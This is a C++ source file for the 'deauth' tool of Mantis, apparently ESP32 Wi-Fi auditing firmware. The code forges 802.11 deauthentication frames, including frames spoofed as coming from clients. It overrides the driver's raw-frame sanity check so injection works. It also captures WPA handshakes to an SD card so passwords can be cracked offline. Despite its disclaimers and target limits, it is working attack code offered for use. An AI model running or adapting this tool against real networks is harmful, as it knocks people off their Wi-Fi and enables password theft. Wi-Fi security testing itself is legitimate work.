// Mantis - tool "deauth": targeted deauthentication, for AUTHORIZED testing of your own network.
//
// Sends 802.11 deauthentication frames to one access point you name (optionally to one of its
// clients). It is the standard Wi-Fi audit technique: it tells whether a network is protected
// against it (802.11w / PMF), and it forces a reconnection so the WPA handshake can be captured
// (the monitor) and the password tested offline. Use it ONLY on networks you own, or that you are
// authorized in writing to test.
//
// It aims at one BSSID, which must already be in the Wi-Fi scanner table, so you always know what
// you are pointing at. There is no "deauth everything" and no jamming: those hit devices you are
// not authorized to touch. Guide: docs/tools/deauth.md
//
// SPDX-License-Identifier: GPL-3.0-only
// Copyright (C) 2026 SmartiLab
#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>

#include <cstdio>
#include <cstdlib>
#include <cstring>

#include "core/log.h"
#include "core/tool.h"
#include "core/wifi_radio.h"
#include "drivers/sdcard.h"
#include "hal/hal.h"
#include "tools/deauth/deauth.h"
#include "tools/link/link.h"
#include "tools/monitor/monitor.h"
#include "tools/wifiscan/wifiscan.h"

// From IDF 5 the Wi-Fi library refuses to inject deauthentication and disassociation frames
// through esp_wifi_80211_tx. Overriding this internal check is the documented way to let a board
// run the authorized 802.11w and handshake tests this tool exists for.
extern "C" int ieee80211_raw_frame_sanity_check(int32_t, int32_t, int32_t) { return 0; }

namespace mantis {

namespace {

constexpr uint32_t kMaxSeconds = 120;
constexpr uint32_t kDefaultSeconds = 10;
constexpr uint32_t kBurstGapMs = 20;     // a burst of frames every 20 ms
constexpr int kFramesPerBurst = 8;
constexpr uint8_t kBroadcast[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

bool g_running = false;
uint8_t g_bssid[6] = {};
uint8_t g_client[6] = {};
bool g_hasClient = false;
uint8_t g_channel = 0;
char g_ssid[33] = "";
uint32_t g_until = 0;
uint32_t g_lastBurst = 0;
uint32_t g_sent = 0;
uint32_t g_failed = 0;  // frames the driver refused: if this stays 0, injection works

// Remote mode (this board is the link master; the C5 does the radio work and streams the capture to
// our SD). The accessors below mirror what the C5 reports in AttackStat frames.
bool g_remote = false;
uint32_t g_remoteSecs = 0;    // seconds left, as the C5 reports

// handshake: kick the clients, then listen for the reconnection and capture the WPA handshake.
enum class Hs { None, Kick, Listen };
Hs g_hs = Hs::None;
uint32_t g_hsListenUntil = 0;
uint32_t g_hsEapolBase = 0;
uint32_t g_hsEapol = 0;     // result of the last handshake
char g_hsPath[64] = "";
bool g_hsDone = false;
bool g_hsCaptured = false;

bool parseMac(const char* s, uint8_t out[6]) {
    unsigned b[6];
    if (sscanf(s, "%x:%x:%x:%x:%x:%x", &b[0], &b[1], &b[2], &b[3], &b[4], &b[5]) != 6) return false;
    for (int i = 0; i < 6; ++i) {
        if (b[i] > 0xFF) return false;
        out[i] = static_cast<uint8_t>(b[i]);
    }
    return true;
}

// One deauthentication frame: addr1 destination, addr2 source, addr3 BSSID, reason 7.
void sendDeauth(const uint8_t* dst, const uint8_t* src, const uint8_t* bssid) {
    uint8_t f[26] = {0xC0, 0x00, 0x00, 0x00};
    memcpy(f + 4, dst, 6);
    memcpy(f + 10, src, 6);
    memcpy(f + 16, bssid, 6);
    f[22] = 0x00;
    f[23] = 0x00;
    f[24] = 0x07;  // reason: class-3 frame from a non-associated station
    f[25] = 0x00;
    if (esp_wifi_80211_tx(WIFI_IF_STA, f, sizeof(f), false) != ESP_OK) ++g_failed;
}

void stopDeauth() {
    if (!g_running) return;
    g_running = false;
    wifiradio::release(&stopDeauth);
    MLOGI("deauth", "stopped: %lu frames sent, %lu refused", static_cast<unsigned long>(g_sent),
          static_cast<unsigned long>(g_failed));
}

void burst() {
    for (int i = 0; i < kFramesPerBurst; ++i) {
        const uint8_t* dst = g_hasClient ? g_client : kBroadcast;
        sendDeauth(dst, g_bssid, g_bssid);                        // from the access point
        if (g_hasClient) sendDeauth(g_bssid, g_client, g_bssid);  // and spoofed from the client
        g_sent += g_hasClient ? 2 : 1;
    }
}

void startListen() {
    monitor::lock(g_channel);
    if (capture::start(g_hsPath, sizeof(g_hsPath))) {
        g_hsEapolBase = monitor::eapolCount();
        g_hs = Hs::Listen;
        g_hsListenUntil = millis() + 20000;  // 20 s to catch the reconnection
        MLOGI("handshake", "kicked; listening on channel %u, saving to %s", g_channel, g_hsPath);
    } else {
        g_hs = Hs::None;
        MLOGW("handshake", "cannot capture: no SD card or no memory");
    }
}

void finishHandshake() {
    const uint32_t eapol = monitor::eapolCount() - g_hsEapolBase;
    capture::stop();
    monitor::stop();
    g_hs = Hs::None;
    g_hsEapol = eapol;
    g_hsDone = true;
    g_hsCaptured = eapol >= 4;
    if (eapol >= 4) {
        MLOGI("handshake", "captured: %lu EAPOL frames in %s - a full WPA handshake", (unsigned long)eapol, g_hsPath);
    } else if (eapol > 0) {
        MLOGW("handshake", "%lu EAPOL frames in %s - partial, run 'handshake' again", (unsigned long)eapol, g_hsPath);
    } else {
        MLOGW("handshake", "no EAPOL in %s - no device reconnected (none connected, or 802.11w protects it)",
              g_hsPath);
    }
}

// Local transmit: points this board's radio at `bssid` on `channel` and starts sending. `client`
// null for a broadcast deauth. On the C5 this runs for real; on the S3 only when there is no C5.
bool beginDeauthLocal(const uint8_t* bssid, const uint8_t* client, uint32_t seconds, uint8_t channel,
                      const char* ssid) {
    if (seconds < 1) seconds = 1;
    if (seconds > kMaxSeconds) seconds = kMaxSeconds;
    memcpy(g_bssid, bssid, 6);
    g_hasClient = client != nullptr;
    if (client) memcpy(g_client, client, 6);
    g_channel = channel;
    strncpy(g_ssid, ssid ? ssid : "", sizeof(g_ssid) - 1);
    g_ssid[sizeof(g_ssid) - 1] = '\0';
    g_remote = false;
    wifiradio::claim(&stopDeauth);  // takes the radio from the scanner or the monitor
    esp_wifi_set_channel(g_channel, WIFI_SECOND_CHAN_NONE);
    g_sent = 0;
    g_failed = 0;
    g_lastBurst = 0;
    g_until = millis() + seconds * 1000;
    g_running = true;
    MLOGW("deauth", "targeting %02X:%02X:%02X:%02X:%02X:%02X (\"%s\") channel %u for %lu s - authorized use only",
          g_bssid[0], g_bssid[1], g_bssid[2], g_bssid[3], g_bssid[4], g_bssid[5], g_ssid, g_channel,
          static_cast<unsigned long>(seconds));
    return true;
}

// Public start: aims at a scanned BSSID. When the C5 is on the link it transmits there (its antenna
// reaches targets the S3 cannot even hear, 5 GHz included); otherwise this board transmits.
bool beginDeauth(const uint8_t* bssid, const uint8_t* client, uint32_t seconds) {
    wifiscan::Network net;
    if (!wifiscan::find(bssid, net)) return false;
    if (c5::available()) {
        if (seconds < 1) seconds = 1;
        if (seconds > kMaxSeconds) seconds = kMaxSeconds;
        memcpy(g_bssid, bssid, 6);
        g_hasClient = client != nullptr;
        if (client) memcpy(g_client, client, 6);
        g_channel = net.channel;
        strncpy(g_ssid, net.ssid, sizeof(g_ssid) - 1);
        g_ssid[sizeof(g_ssid) - 1] = '\0';
        g_sent = 0;
        g_failed = 0;
        g_remoteSecs = seconds;
        g_hs = Hs::None;
        g_remote = true;
        g_running = true;
        c5::deauthKick(g_bssid, g_channel, client, seconds);
        return true;
    }
    return beginDeauthLocal(bssid, client, seconds, net.channel, net.ssid);
}

// What the C5 runs when the master asks it to transmit a deauth: a local kick, channel given.
bool kickLocal(const uint8_t* bssid, uint8_t channel, const uint8_t* client, uint32_t seconds) {
    return beginDeauthLocal(bssid, client, seconds, channel, "");
}

bool beginHandshake(const uint8_t* bssid, uint32_t kick) {
    if (!sdcard::mounted()) return false;  // this board's SD receives and saves the capture
    if (kick < 1) kick = 1;
    if (kick > 10) kick = 10;
    wifiscan::Network net;
    if (!wifiscan::find(bssid, net)) return false;
    if (c5::available()) {  // the C5 kicks and captures the EAPOL (5 GHz included); it streams to our SD
        memcpy(g_bssid, bssid, 6);
        g_channel = net.channel;
        strncpy(g_ssid, net.ssid, sizeof(g_ssid) - 1);
        g_ssid[sizeof(g_ssid) - 1] = '\0';
        g_hasClient = false;
        g_sent = 0;
        g_hsEapol = 0;
        g_hsDone = false;
        g_hsCaptured = false;
        g_hs = Hs::Kick;
        g_remoteSecs = kick;
        g_remote = true;
        g_running = true;
        c5::handshake(g_bssid, g_channel, kick);  // opens the PCAP file on our SD, then asks the C5
        strncpy(g_hsPath, c5::captureFile(), sizeof(g_hsPath) - 1);
        g_hsPath[sizeof(g_hsPath) - 1] = '\0';
        MLOGW("handshake", "handshake on \"%s\" channel %u via the C5 - authorized use only", g_ssid, g_channel);
        return true;
    }
    if (!beginDeauthLocal(bssid, nullptr, kick, net.channel, net.ssid)) return false;
    g_hs = Hs::Kick;
    g_hsDone = false;
    g_hsCaptured = false;
    g_hsPath[0] = '\0';
    MLOGW("handshake", "handshake on \"%s\" channel %u - authorized use only", g_ssid, g_channel);
    return true;
}

// What the C5 runs for a handshake: kick locally, then startListen() captures the EAPOL, which the
// capture streams (EAPOL-only) to the master's SD. The master mirrors progress from AttackStat.
bool handshakeLocal(const uint8_t* bssid, uint8_t channel, uint32_t kick) {
    if (kick < 1) kick = 1;
    if (kick > 10) kick = 10;
    if (!beginDeauthLocal(bssid, nullptr, kick, channel, "")) return false;
    g_hs = Hs::Kick;
    g_hsDone = false;
    g_hsCaptured = false;
    return true;
}

void printUsage(Output& out) {
    out.println("usage: deauth <bssid> [client-mac] [seconds]   (bssid must be in 'wifi scan')");
    out.println("       deauth stop");
    out.println("Only on networks you own or are authorized in writing to test.");
}

void cmdDeauth(int argc, const char* const argv[], Output& out, void*) {
    if (argc < 2) {
        if (g_running) {
            const int32_t left = static_cast<int32_t>(g_until - millis()) / 1000;
            out.printf("  running on \"%s\" %02X:%02X:%02X:%02X:%02X:%02X, channel %u\r\n", g_ssid, g_bssid[0],
                       g_bssid[1], g_bssid[2], g_bssid[3], g_bssid[4], g_bssid[5], g_channel);
            out.printf("  %lu frames sent, %lu refused, %ld s left ('deauth stop' to end)\r\n",
                       static_cast<unsigned long>(g_sent), static_cast<unsigned long>(g_failed),
                       static_cast<long>(left < 0 ? 0 : left));
        } else {
            out.println("  not running");
            printUsage(out);
        }
        return;
    }
    if (equalsIgnoreCase(argv[1], "stop")) {
        const bool was = g_running;
        stopDeauth();
        out.println(was ? "  stopped" : "  not running");
        return;
    }

    uint8_t bssid[6];
    if (!parseMac(argv[1], bssid)) {
        out.println("  the first argument must be a BSSID, like 04:95:E6:E4:2B:F2");
        printUsage(out);
        return;
    }
    wifiscan::Network net;
    if (!wifiscan::find(bssid, net)) {
        out.println("  that BSSID is not in the scan table.");
        out.println("  run 'wifi scan' first: you can only deauth a network you have seen.");
        return;
    }

    (void)net;
    uint8_t client[6];
    bool hasClient = false;
    uint32_t seconds = kDefaultSeconds;
    for (int i = 2; i < argc; ++i) {
        if (parseMac(argv[i], client)) {
            hasClient = true;
        } else {
            seconds = static_cast<uint32_t>(atoi(argv[i]));
        }
    }
    beginDeauth(bssid, hasClient ? client : nullptr, seconds);
    out.printf("  deauth on \"%s\" %02X:%02X:%02X:%02X:%02X:%02X, channel %u, %lu s\r\n", g_ssid, g_bssid[0],
               g_bssid[1], g_bssid[2], g_bssid[3], g_bssid[4], g_bssid[5], g_channel,
               static_cast<unsigned long>(seconds));
    if (hasClient) {
        out.printf("  client %02X:%02X:%02X:%02X:%02X:%02X\r\n", g_client[0], g_client[1], g_client[2], g_client[3],
                   g_client[4], g_client[5]);
    }
    out.println("  'deauth stop' to end early. Authorized networks only.");
}

void cmdHandshake(int argc, const char* const argv[], Output& out, void*) {
    if (argc < 2) {
        // Read the shared accessors, so it is right whether the handshake runs here or on the C5.
        if (deauth::state() == deauth::State::Listening) {
            out.printf("  listening for the handshake on %s, %lu s left\r\n", deauth::handshakePath(),
                       static_cast<unsigned long>(deauth::secondsLeft()));
            out.printf("  %lu EAPOL frames so far\r\n", static_cast<unsigned long>(deauth::handshakeEapol()));
        } else if (deauth::state() == deauth::State::Kicking) {
            out.println("  kicking the clients...");
        } else if (deauth::handshakeDone()) {
            out.printf("  %s: %lu EAPOL frames saved to %s\r\n",
                       deauth::handshakeCaptured() ? "captured a full WPA handshake" : "no full handshake",
                       static_cast<unsigned long>(deauth::handshakeEapol()), deauth::handshakePath());
        } else {
            out.println("usage: handshake <bssid> [seconds]");
            out.println("  Kicks the clients of your access point, then captures the WPA handshake");
            out.println("  of the reconnection to the SD card, to audit your password offline.");
            out.println("  Only on networks you own or are authorized in writing to test.");
        }
        return;
    }
    uint8_t bssid[6];
    if (!parseMac(argv[1], bssid)) {
        out.println("  usage: handshake <bssid> [seconds]");
        return;
    }
    if (!sdcard::mounted()) {
        out.println("  no SD card: the handshake needs somewhere to be saved");
        return;
    }
    wifiscan::Network net;
    if (!wifiscan::find(bssid, net)) {
        out.println("  that BSSID is not in the scan table: run 'wifi scan' first");
        return;
    }
    const uint32_t kick = argc > 2 ? static_cast<uint32_t>(atoi(argv[2])) : 3;
    beginHandshake(bssid, kick);
    out.printf("  handshake on \"%s\" %02X:%02X:%02X:%02X:%02X:%02X, channel %u\r\n", g_ssid, g_bssid[0], g_bssid[1],
               g_bssid[2], g_bssid[3], g_bssid[4], g_bssid[5], g_channel);
    out.printf("  kicking %lu s, then listening 20 s. Watch the log, or 'handshake' for progress.\r\n",
               static_cast<unsigned long>(kick));
}

class DeauthTool : public Tool {
public:
    const char* id() const override { return "deauth"; }
    const char* title() const override { return "Deauth"; }
    ToolCategory category() const override { return ToolCategory::WiFi; }
    uint32_t requiredCaps() const override { return hal::CapWifi24; }

    void begin(CommandTable& commands) override {
        commands.add({"deauth", "<bssid> [client] [seconds] | stop",
                      "Deauthentication on one network you own or may test (802.11w / handshake)", cmdDeauth,
                      this});
        commands.add({"handshake", "<bssid> [seconds]",
                      "Kick the clients of your network and capture the WPA handshake", cmdHandshake, this});
    }
    void loop() override {
        const uint32_t now = millis();
        if (g_remote) return;  // the C5 transmits and captures; this board only mirrors its status
        if (g_running) {
            if (static_cast<int32_t>(now - g_until) >= 0) {
                stopDeauth();
                if (g_hs == Hs::Kick) startListen();  // from kicking to listening
                return;
            }
            if (now - g_lastBurst < kBurstGapMs) return;
            g_lastBurst = now;
            burst();
            return;
        }
        if (g_hs == Hs::Listen && static_cast<int32_t>(now - g_hsListenUntil) >= 0) finishHandshake();
    }
};

}  // namespace

// ---- public API, shared with the Deauth screen ------------------------------------------------

namespace deauth {

bool start(const uint8_t* bssid, const uint8_t* client, uint32_t seconds) {
    return beginDeauth(bssid, client, seconds);
}
bool startHandshake(const uint8_t* bssid, uint32_t kickSeconds) {
    return beginHandshake(bssid, kickSeconds);
}
void stop() {
    if (g_remote) {  // the C5 is doing the work: tell it to stop; our file closes on CaptureEnd
        c5::attackStop();
        g_running = false;
        g_remote = false;
        g_hs = Hs::None;
        return;
    }
    stopDeauth();
    if (g_hs != Hs::None) {
        if (g_hs == Hs::Listen) finishHandshake();
        g_hs = Hs::None;
    }
}

bool remoteKick(const uint8_t* bssid, uint8_t channel, const uint8_t* client, uint32_t seconds) {
    return kickLocal(bssid, channel, client, seconds);
}
bool remoteHandshake(const uint8_t* bssid, uint8_t channel, uint32_t kick) {
    return handshakeLocal(bssid, channel, kick);
}

// The master mirrors the C5's progress so the screen's accessors read right in remote mode.
void ingestStatus(State st, uint32_t framesOrEapol, uint32_t secondsLeft) {
    if (!g_remote) return;
    g_remoteSecs = secondsLeft;
    switch (st) {
        case State::Deauth:    g_hs = Hs::None;  g_running = true;  g_sent = framesOrEapol; break;
        case State::Kicking:   g_hs = Hs::Kick;  g_running = true; break;
        case State::Listening: g_hs = Hs::Listen; g_running = true; g_hsEapol = framesOrEapol; break;
        case State::Idle:
            g_running = false;
            if (g_hs != Hs::None) {  // a handshake just finished: this frame carries the final EAPOL count
                g_hsEapol = framesOrEapol;
                g_hsDone = true;
                g_hsCaptured = g_hsEapol >= 4;
            }
            g_hs = Hs::None;
            g_remote = false;
            break;
    }
}

void setRemotePath(const char* path) {
    strncpy(g_hsPath, path ? path : "", sizeof(g_hsPath) - 1);
    g_hsPath[sizeof(g_hsPath) - 1] = '\0';
}

State state() {
    if (g_hs == Hs::Kick) return State::Kicking;
    if (g_hs == Hs::Listen) return State::Listening;
    return g_running ? State::Deauth : State::Idle;
}
bool busy() { return state() != State::Idle; }
const char* targetSsid() { return g_ssid; }
const uint8_t* targetBssid() { return g_bssid; }
uint8_t targetChannel() { return g_channel; }
uint32_t framesSent() { return g_sent; }
uint32_t secondsLeft() {
    if (g_remote) return g_remoteSecs;  // the C5 reports it
    const uint32_t until = g_hs == Hs::Listen ? g_hsListenUntil : g_until;
    const int32_t left = static_cast<int32_t>(until - millis()) / 1000;
    return left < 0 ? 0 : static_cast<uint32_t>(left);
}
uint32_t handshakeEapol() {
    if (g_remote) return g_hsEapol;  // mirrored from the C5
    if (g_hs == Hs::Listen) return monitor::eapolCount() - g_hsEapolBase;
    return g_hsEapol;
}
const char* handshakePath() { return g_hsPath; }
bool handshakeDone() { return g_hsDone; }
bool handshakeCaptured() { return g_hsCaptured; }

}  // namespace deauth

}  // namespace mantis

using mantis::DeauthTool;
MANTIS_TOOL(DeauthTool)
